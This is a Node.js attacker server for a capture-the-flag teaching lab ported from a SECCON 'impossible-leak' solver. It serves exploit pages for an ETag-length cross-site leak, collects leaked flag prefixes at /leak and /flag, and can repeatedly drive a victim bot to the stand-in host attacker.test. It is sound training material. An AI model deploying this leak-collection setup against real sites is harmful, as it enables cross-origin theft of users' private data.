import fastify from "fastify";
import fs from "node:fs/promises";

// Ported from the SECCON CTF 14 "impossible-leak" author solver.
// The attacker is a plain HTTP server: it hosts the exploit page and collects
// connect-back beacons. The exploit JS runs inside the BOT's browser when the
// bot visits this origin (cross-site: attacker.test -> victim.test).
const BOT_BASE_URL = process.env.BOT_BASE_URL ?? "http://bot:1337";
const CONNECTBACK_URL = process.env.CONNECTBACK_URL ?? "http://attacker.test";
const AUTO_REPORT = process.env.AUTO_REPORT === "1";
const REPORT_COUNT = Number.parseInt(process.env.REPORT_COUNT ?? "5", 10);
// Which exploit page the auto-driver points the bot at. Default "/" = the
// student skeleton (leaks nothing until filled); "/solution" = the reference
// (variant A, CSRF POST); "/getnav" = variant B (GET-nav, reflected rpad).
const EXPLOIT_PATH = process.env.EXPLOIT_PATH ?? "/";
const PORT = "80";

let known = process.env.KNOWN ?? "FLAG{";

const app = fastify();

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const reportUrl = (url) =>
  fetch(`${BOT_BASE_URL}/api/report`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ url }),
  }).then((r) => r.text());

app.get("/", async (req, reply) => {
  // Student skeleton (TODO blocks). Leaks nothing until completed.
  // no-store: the attacker page must never be heuristic-cached by the browser,
  // else edits/rebuilds show a stale page. (Only the VICTIM caching is the lab.)
  reply
    .header("Cache-Control", "no-store")
    .type("text/html; charset=utf-8")
    .send(await fs.readFile("public/index.html"));
});

app.get("/solution", async (req, reply) => {
  // Reference exploit for comparison (like lab09's client-solution).
  reply
    .header("Cache-Control", "no-store")
    .type("text/html; charset=utf-8")
    .send(await fs.readFile("public/index.solution.html"));
});

app.get("/getnav", async (req, reply) => {
  // Teaching variant B: same ETag-length leak driven by top-level GET navigation
  // with a reflected `rpad` response pad (no CSRF POST, no planted notes, no
  // Lax-POST 2-min window). Set EXPLOIT_PATH=/getnav to point the bot at it.
  reply
    .header("Cache-Control", "no-store")
    .type("text/html; charset=utf-8")
    .send(await fs.readFile("public/getnav.html"));
});

app.get("/healthz", async (req, reply) => {
  reply.type("text/plain").send("ok");
});

app.post("/debug", async (req, reply) => {
  console.log("[DEBUG]", req.body);
  return "";
});

app.post("/leak", async (req, reply) => {
  known = req.body;
  console.log({ known });
  return "";
});

app.post("/flag", async (req, reply) => {
  const flag = req.body;
  console.log({ flag });
  return "";
});

// Optional driver: keep reporting the connect-back URL to the bot so each bot
// visit continues leaking from the latest `known` prefix. Off by default;
// enable with AUTO_REPORT=1 (or drive manually via the bot's report form).
app.listen({ port: Number.parseInt(PORT, 10), host: "0.0.0.0" }).then(async () => {
  console.log(`lab06 attacker listening on :${PORT}`);
  if (!AUTO_REPORT) return;
  await sleep(3_000);
  for (let i = 0; i < REPORT_COUNT; i++) {
    console.log(`Report: ${i + 1}`);
    try {
      await reportUrl(`${CONNECTBACK_URL}${EXPLOIT_PATH}?known=${encodeURIComponent(known)}`);
    } catch (e) {
      console.error(e);
    }
  }
});
